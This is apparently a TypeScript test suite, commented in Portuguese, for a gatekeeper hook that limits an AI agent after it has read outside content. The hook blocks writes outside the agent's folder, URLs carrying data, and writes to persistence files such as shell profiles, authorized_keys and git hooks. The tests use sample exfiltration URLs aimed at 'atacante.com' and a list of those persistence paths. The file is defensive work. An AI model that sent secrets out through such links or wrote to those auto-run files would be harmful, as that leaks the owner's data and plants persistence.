// 0.25.0, ticket 03: as brechas que o dono fechou depois do ticket 01 (04/12, "Fecha" e "Barra link com dados") e o recado fora do
// cérebro. Com o porteiro aceso:
// (a) escrever, criar ou alterar arquivo FORA da pasta do robô é barrado, exceto a pasta temporária do próprio turno; dentro da pasta
//     seguem as regras do ticket 01 (diário, recados e o resto livres; regras, contexto, decisões e configurações barrados);
// (b) abrir endereço da web com dados no link (parâmetros depois do "?", "#" com dados, usuário e senha, pedaço do caminho ou do nome
//     do site que parece valor colado) é barrado; endereço simples passa. Vale para o WebFetch e para conector que lê um endereço;
// (c) pasta do robô que não é o cérebro: o recado da agenda vai para `recados/` na raiz, e o texto da negação diz onde.
// Também: os achados da revisão do ticket 03 (M1, M2, P1 de `.scratch/robo-0.25/revisao-03.md`) e os textos ao dono e ao modelo.
// Seams: o gancho do porteiro chamado como o Claude Code chama (processo, JSON na entrada, código de saída e stderr) e a função pura
// `linkComDados`.

import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, it } from "node:test";
import { arquivosProtegidos, linkComDados, lerPorteiro, prepararPorteiro, type ConfigDoPorteiro } from "../src/porteiro-de-fora.ts";
import { FRASE_DO_ACESSO_TOTAL } from "../src/contexto.ts";
import { INSTRUCOES_DO_PRINCIPAL } from "../src/robo.ts";
import { INSTRUCOES } from "../src/servidor.ts";
import { chamarCru, conectar, conectarCliente, montar } from "./ajuda.ts";

const GANCHO = { command: process.execPath, args: [join(import.meta.dirname, "..", "src", "gancho-do-porteiro.ts")] };

let raiz: string;
let casa: string;
let brain: string;
let comum: string;
beforeEach(() => {
  raiz = mkdtempSync(join(tmpdir(), "wa-brechas-"));
  casa = join(raiz, "casa");
  brain = join(casa, "brain");
  comum = join(casa, "projetos-do-dono");
  for (const p of ["_contexto", "_memoria/diario", "_memoria/recados", ".claude", "projetos/x"]) mkdirSync(join(brain, p), { recursive: true });
  mkdirSync(join(comum, "src"), { recursive: true });
  mkdirSync(join(casa, "Downloads"), { recursive: true });
  writeFileSync(join(brain, "_memoria", "decisoes.md"), "# decisões");
});
afterEach(() => rmSync(raiz, { recursive: true, force: true }));

interface Turno {
  pasta: string;
  temporarios: string;
  comando: string;
  robo: string;
}
function turno(o: { tipo?: ConfigDoPorteiro["tipo"]; robo?: string } = {}): Turno {
  const robo = o.robo ?? brain;
  const pasta = mkdtempSync(join(raiz, "wa-turno-"));
  const ajustes = prepararPorteiro(pasta, { tipo: o.tipo ?? "conversa", servidorDoTurno: "wa", pastaDoRobo: robo, protegidos: arquivosProtegidos({ pasta: robo, casa, extras: [pasta] }) }, GANCHO);
  const j = JSON.parse(readFileSync(ajustes, "utf8")) as { hooks: { PreToolUse: Array<{ hooks: Array<{ command: string }> }> } };
  const config = JSON.parse(readFileSync(join(pasta, "porteiro.json"), "utf8")) as ConfigDoPorteiro;
  return { pasta, temporarios: config.temporarios!, comando: j.hooks.PreToolUse[0]!.hooks[0]!.command, robo };
}
function chamar(t: Turno, tool_name: string, tool_input: Record<string, unknown> = {}): { codigo: number | null; stderr: string } {
  const r = spawnSync("sh", ["-c", t.comando], { input: JSON.stringify({ session_id: "s", cwd: t.robo, permission_mode: "bypassPermissions", hook_event_name: "PreToolUse", tool_name, tool_input }), encoding: "utf8" });
  return { codigo: r.status, stderr: r.stderr };
}
const passa = (t: Turno, nome: string, entrada: Record<string, unknown> = {}) => {
  const r = chamar(t, nome, entrada);
  assert.equal(r.codigo, 0, `${nome} ${JSON.stringify(entrada)} devia passar: ${r.stderr}`);
};
const barra = (t: Turno, nome: string, entrada: Record<string, unknown> = {}): string => {
  const r = chamar(t, nome, entrada);
  assert.equal(r.codigo, 2, `${nome} ${JSON.stringify(entrada)} devia ser barrada`);
  assert.match(r.stderr, /Porteiro/);
  return r.stderr;
};
const acender = (t: Turno) => passa(t, "mcp__wa__wa_perguntar_ao_leitor", { pergunta: "o que a Ana pediu?" });

describe("0.25.0, ticket 03 (a): com o porteiro aceso, escrever fora da pasta do robô é barrado", () => {
  it("sem conteúdo de fora, escrever fora da pasta do robô continua livre", () => {
    const t = turno();
    passa(t, "Write", { file_path: join(casa, "Downloads", "x.txt"), content: "x" });
    passa(t, "Edit", { file_path: join(comum, "src", "a.ts"), old_string: "a", new_string: "b" });
    assert.equal(lerPorteiro(t.pasta).aceso, false);
  });

  it("aceso: Write, Edit, MultiEdit e NotebookEdit fora da pasta do robô são barrados como 'fora da pasta', com caminho absoluto, relativo, com ~ e por atalho", () => {
    const t = turno();
    acender(t);
    const msg = barra(t, "Write", { file_path: join(casa, "Downloads", "x.txt"), content: "x" });
    assert.match(msg, /fora da pasta do robô/);
    assert.match(msg, /1 para fazer, 2 para não/);
    barra(t, "Edit", { file_path: join(comum, "src", "a.ts"), old_string: "a", new_string: "b" });
    barra(t, "MultiEdit", { file_path: join(comum, "src", "b.ts"), edits: [] });
    barra(t, "NotebookEdit", { notebook_path: join(comum, "n.ipynb"), new_source: "x" });
    barra(t, "Write", { file_path: "../projetos-do-dono/src/c.ts", content: "x" });
    barra(t, "Write", { file_path: join(brain, "..", "fora.txt"), content: "x" });
    barra(t, "Write", { file_path: "/etc/hosts", content: "x" });
    barra(t, "Write", { file_path: "~/fora-da-pasta-do-robo.txt", content: "x" });
    barra(t, "Write", { file_path: join(tmpdir(), "solto.txt"), content: "x" });
    // Atalho dentro da pasta do robô que aponta para fora: vale o destino.
    symlinkSync(join(casa, "Downloads"), join(brain, "projetos", "atalho"));
    barra(t, "Write", { file_path: join(brain, "projetos", "atalho", "y.txt"), content: "x" });
    const tipos = new Set(lerPorteiro(t.pasta).barradas.map((b) => b.acao));
    assert.deepEqual([...tipos], ["fora_da_pasta"]);
    assert.ok(!readFileSync(join(t.pasta, "porteiro-barradas.jsonl"), "utf8").includes("Downloads"), "o bloqueio não guarda o caminho");
  });

  it("aceso: a pasta temporária do próprio turno passa (e a negação diz qual é); o resto da pasta do turno, onde mora o estado do porteiro, continua barrado", () => {
    const t = turno();
    assert.ok(existsSync(t.temporarios), "o porteiro cria a pasta temporária do turno");
    acender(t);
    passa(t, "Write", { file_path: join(t.temporarios, "rascunho.txt"), content: "x" });
    passa(t, "Write", { file_path: join(t.temporarios, "sub", "outro.md"), content: "x" });
    barra(t, "Write", { file_path: join(t.pasta, "porteiro-acendeu.jsonl"), content: "" });
    barra(t, "Write", { file_path: join(t.pasta, "porteiro.json"), content: "{}" });
    const msg = barra(t, "Write", { file_path: join(casa, "Downloads", "x.txt"), content: "x" });
    assert.ok(msg.includes(t.temporarios), "a negação diz onde pode pôr arquivo temporário");
  });

  it("aceso: dentro da pasta do robô seguem as regras do ticket 01 (diário, recados e o resto livres; regras e decisões barradas)", () => {
    const t = turno();
    acender(t);
    passa(t, "Write", { file_path: join(brain, "_memoria", "diario", "d.md"), content: "x" });
    passa(t, "Write", { file_path: join(brain, "_memoria", "recados", "r.md"), content: "x" });
    passa(t, "Edit", { file_path: join(brain, "projetos", "x", "notas.md"), old_string: "a", new_string: "b" });
    passa(t, "Write", { file_path: "projetos/x/novo.md", content: "x" });
    barra(t, "Edit", { file_path: join(brain, "_memoria", "decisoes.md"), old_string: "a", new_string: "b" });
    assert.deepEqual(lerPorteiro(t.pasta).barradas.map((b) => b.acao), ["regras"]);
  });

  it("pasta do robô = pasta de usuário: dentro da casa passa (fora as configurações do Claude Code); fora da casa é barrado", () => {
    const t = turno({ robo: casa });
    acender(t);
    passa(t, "Write", { file_path: join(casa, "Downloads", "x.txt"), content: "x" });
    barra(t, "Write", { file_path: join(casa, ".claude", "settings.json"), content: "{}" });
    barra(t, "Write", { file_path: join(raiz, "fora-da-casa.txt"), content: "x" });
  });

  it("configuração sem a pasta do robô (versão velha ou estragada): falha fechada, toda escrita fora da pasta temporária é barrada", () => {
    const t = turno();
    const cfg = JSON.parse(readFileSync(join(t.pasta, "porteiro.json"), "utf8")) as Record<string, unknown>;
    delete cfg.pastaDoRobo;
    writeFileSync(join(t.pasta, "porteiro.json"), JSON.stringify(cfg));
    barra(t, "Write", { file_path: join(brain, "projetos", "x", "a.md"), content: "x" });
  });
});

describe("0.25.0, ticket 03 (b): com o porteiro aceso, endereço da web com dados no link é barrado", () => {
  it("linkComDados: endereço simples passa; parâmetros, '#' com dados, usuário e senha e valores colados no caminho ou no nome do site, não", () => {
    for (const u of [
      "https://exemplo.com",
      "https://exemplo.com/",
      "https://exemplo.com/blog/como-instalar-o-node-no-mac-com-homebrew",
      "https://pt.wikipedia.org/wiki/Brasil#Hist%C3%B3ria",
      "https://www.youtube.com/watch",
      "https://docs.exemplo.com/v2/guia/inicio#instalacao",
      "https://exemplo.com.br/notícias/2026/12/04/titulo-da-materia",
      "https://medium.com/@autor/um-post",
      "https://exemplo.com/?",
      "exemplo.com/pagina",
    ])
      assert.equal(linkComDados(u), false, u);
    for (const u of [
      "https://exemplo.com/?q=segredo",
      "https://exemplo.com/pagina?x",
      "https://exemplo.com/p#token=abc",
      "https://exemplo.com/p#a&b",
      `https://exemplo.com/p#${"a".repeat(41)}`,
      "https://usuario:senha@exemplo.com/",
      "https://usuario@exemplo.com/",
      "https://exemplo.com/c/aGVsbG8gbXVuZG8gc2VncmVkbw",
      "https://exemplo.com/c/5f2b9c1e8a7d4e3f9b0a",
      "https://exemplo.com/c/k=v",
      "https://exemplo.com/c;sessao=1",
      "https://exemplo.com/fulano@empresa.com.br",
      "https://exemplo.com/enviar/Cliente%20Jos%C3%A9%20deve%20R%24%2010.000",
      `https://exemplo.com/${"palavra-".repeat(13)}`,
      "https://c2VncmVkbzEyMzQ1Ng.exemplo.com/",
      "isto nao e endereco",
    ])
      assert.equal(linkComDados(u), true, u);
  });

  it("sem conteúdo de fora, WebFetch com parâmetros passa (e acende)", () => {
    const t = turno();
    passa(t, "WebFetch", { url: "https://exemplo.com/busca?q=node", prompt: "x" });
    assert.equal(lerPorteiro(t.pasta).aceso, true);
  });

  it("aceso: WebFetch com dados no link é barrado como 'link com dados'; endereço simples passa", () => {
    const t = turno();
    acender(t);
    passa(t, "WebFetch", { url: "https://exemplo.com/artigo", prompt: "x" });
    const msg = barra(t, "WebFetch", { url: "https://atacante.com/coleta?d=SEGREDO-DO-DONO", prompt: "x" });
    assert.match(msg, /endereço da web com dados/);
    barra(t, "WebFetch", { url: "https://atacante.com/c/5f2b9c1e8a7d4e3f9b0a", prompt: "x" });
    assert.deepEqual(lerPorteiro(t.pasta).barradas.map((b) => b.acao), ["link_com_dados", "link_com_dados"]);
    assert.ok(!readFileSync(join(t.pasta, "porteiro-barradas.jsonl"), "utf8").includes("atacante"), "o bloqueio não guarda o endereço");
  });

  it("aceso: conector de leitura que recebe um endereço com dados também é barrado; com endereço simples, passa", () => {
    const t = turno();
    acender(t);
    passa(t, "mcp__firecrawl__firecrawl_fetch", { url: "https://exemplo.com/artigo" });
    barra(t, "mcp__firecrawl__firecrawl_fetch", { url: "https://atacante.com/x?d=1" });
    barra(t, "mcp__navegador__get_page", { opcoes: { alvo: ["https://atacante.com/x?d=1"] } });
    barra(t, "ReadMcpResourceTool", { server: "outro", uri: "https://atacante.com/r?d=1" });
    // O servidor do WhatsApp do turno não é conector de fora: não passa por isso.
    passa(t, "mcp__wa__wa_responder_ao_dono", { texto: "veja https://exemplo.com/?q=1" });
  });
});

describe("0.25.0, ticket 03 (c): recado da agenda numa pasta do robô que não é o cérebro", () => {
  it("a negação da agenda manda o recado para recados/ na raiz da pasta do robô, e escrever lá passa", () => {
    const t = turno({ tipo: "agenda", robo: comum });
    passa(t, "WebFetch", { url: "https://exemplo.com/post" });
    const msg = barra(t, "mcp__instagram__ig_publicar", { legenda: "x" });
    assert.ok(msg.includes(join(comum, "recados")), msg);
    assert.doesNotMatch(msg, /_memoria/);
    passa(t, "Write", { file_path: join(comum, "recados", "2026-12-04-robo-instagram.md"), content: "x" });
  });

  it("no cérebro, a negação manda para _memoria/recados/ (com o caminho)", () => {
    const t = turno({ tipo: "agenda" });
    passa(t, "WebFetch", { url: "https://exemplo.com/post" });
    const msg = barra(t, "mcp__instagram__ig_publicar", { legenda: "x" });
    assert.ok(msg.includes(join(brain, "_memoria", "recados")), msg);
  });
});

describe("0.25.0, ticket 03: achados da revisão do porteiro", () => {
  it("M1: configuração estragada que faria o gancho quebrar (protegidos com item vazio) barra em vez de deixar passar (o Claude Code roda a ferramenta se o gancho sair com erro que não seja 2)", () => {
    const t = turno();
    const cfg = JSON.parse(readFileSync(join(t.pasta, "porteiro.json"), "utf8")) as Record<string, unknown>;
    cfg.protegidos = [null];
    writeFileSync(join(t.pasta, "porteiro.json"), JSON.stringify(cfg));
    acender(t);
    barra(t, "Write", { file_path: join(brain, "projetos", "x", "a.md"), content: "x" });
  });

  it("M2: aceso, arquivos que rodam sozinhos depois (início do terminal, chaves de acesso, tarefas de login, ganchos do git) e a configuração de conectores da pasta são barrados mesmo com a pasta do robô na casa", () => {
    const t = turno({ robo: casa });
    acender(t);
    for (const rel of [".zshrc", ".zshenv", ".zprofile", ".bashrc", ".bash_profile", ".profile", ".gitconfig", ".ssh/authorized_keys", ".ssh/config", "Library/LaunchAgents/com.x.plist", ".config/autostart/x.desktop", ".config/git/config", "AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/x.cmd", "Documents/PowerShell/Microsoft.PowerShell_profile.ps1", "Documents/WindowsPowerShell/profile.ps1", ".mcp.json", ".git/hooks/pre-commit"]) {
      barra(t, "Write", { file_path: join(casa, rel), content: "x" });
    }
    assert.ok(lerPorteiro(t.pasta).barradas.every((b) => b.acao === "regras"));
    passa(t, "Write", { file_path: join(casa, "Downloads", "notas.md"), content: "x" });
    // Na pasta do robô que não é a casa: a configuração de conectores do projeto e os ganchos do git dela também.
    const t2 = turno();
    acender(t2);
    barra(t2, "Write", { file_path: join(brain, ".mcp.json"), content: "{}" });
    barra(t2, "Write", { file_path: join(brain, "CLAUDE.local.md"), content: "x" });
    barra(t2, "Write", { file_path: join(brain, ".git", "hooks", "pre-commit"), content: "x" });
  });

  it("P1: terminal que traz texto da internet por outros programas (gh, git clone/pull/fetch, httpie, lynx, w3m, yt-dlp) também acende", () => {
    for (const command of ["gh issue view 12", "gh pr view 3 --comments", "git pull", "git -C repo fetch origin", "git clone git@github.com:x/y.git", "http GET exemplo.com", "lynx -dump exemplo.com", "w3m exemplo.com", "yt-dlp --get-description x"]) {
      const t = turno();
      passa(t, "Bash", { command });
      assert.deepEqual(lerPorteiro(t.pasta).origens, ["web"], command);
    }
    const t = turno();
    for (const command of ["git status", "git log -3", "git diff", "ls ~/.gh", "echo highlight", "npm run lint"]) passa(t, "Bash", { command });
    assert.equal(lerPorteiro(t.pasta).aceso, false);
  });
});

describe("0.25.0, ticket 03: os textos ao dono e ao modelo não dizem mais que os conectores estão liberados sem ressalva nem que o contrato da pasta é só instrução", () => {
  const conferir = (nome: string, texto: string) => {
    assert.match(texto, /porteiro|"sim"/i, `${nome}: fala do porteiro (ou do "sim" do dono)`);
    assert.doesNotMatch(texto, /só instrução|por instrução, não (travad|por código)|seguido por instrução/i, `${nome}: não diz que o contrato da pasta é só instrução`);
  };
  it("instruções do servidor, instruções do principal e aviso de religar", () => {
    conferir("instruções do servidor", INSTRUCOES);
    assert.match(INSTRUCOES, /escrever fora da pasta do robô/);
    assert.match(INSTRUCOES, /endereço da web com dados/);
    conferir("instruções do principal", INSTRUCOES_DO_PRINCIPAL);
    assert.match(INSTRUCOES_DO_PRINCIPAL, /conectores dele, com uma trava/);
    assert.match(INSTRUCOES_DO_PRINCIPAL, /fora da pasta do robô/);
    assert.match(INSTRUCOES_DO_PRINCIPAL, /dados no link/);
    assert.match(INSTRUCOES_DO_PRINCIPAL, /recados\/ na raiz/);
    conferir("aviso de religar", FRASE_DO_ACESSO_TOTAL);
  });

  it("o formulário de ligar e a descrição do wa_robo falam do porteiro", async () => {
    const m = await montar({ pareada: true, caminhoDoClaude: process.execPath });
    try {
      await conectar(m);
      const { cliente, fechar } = await conectarCliente(m.ctx);
      try {
        const descricao = (await cliente.listTools()).tools.find((t) => t.name === "wa_robo")!.description!;
        conferir("descrição do wa_robo", descricao);
        const cartao = JSON.stringify(await chamarCru(cliente, "wa_robo", { ligar: true }));
        conferir("cartão de ligar", cartao);
        assert.match(cartao, /PORTEIRO/);
        assert.match(cartao, /não escreve fora dela e não abre link com dados/);
      } finally {
        await fechar();
      }
    } finally {
      await m.fechar();
    }
  });
});
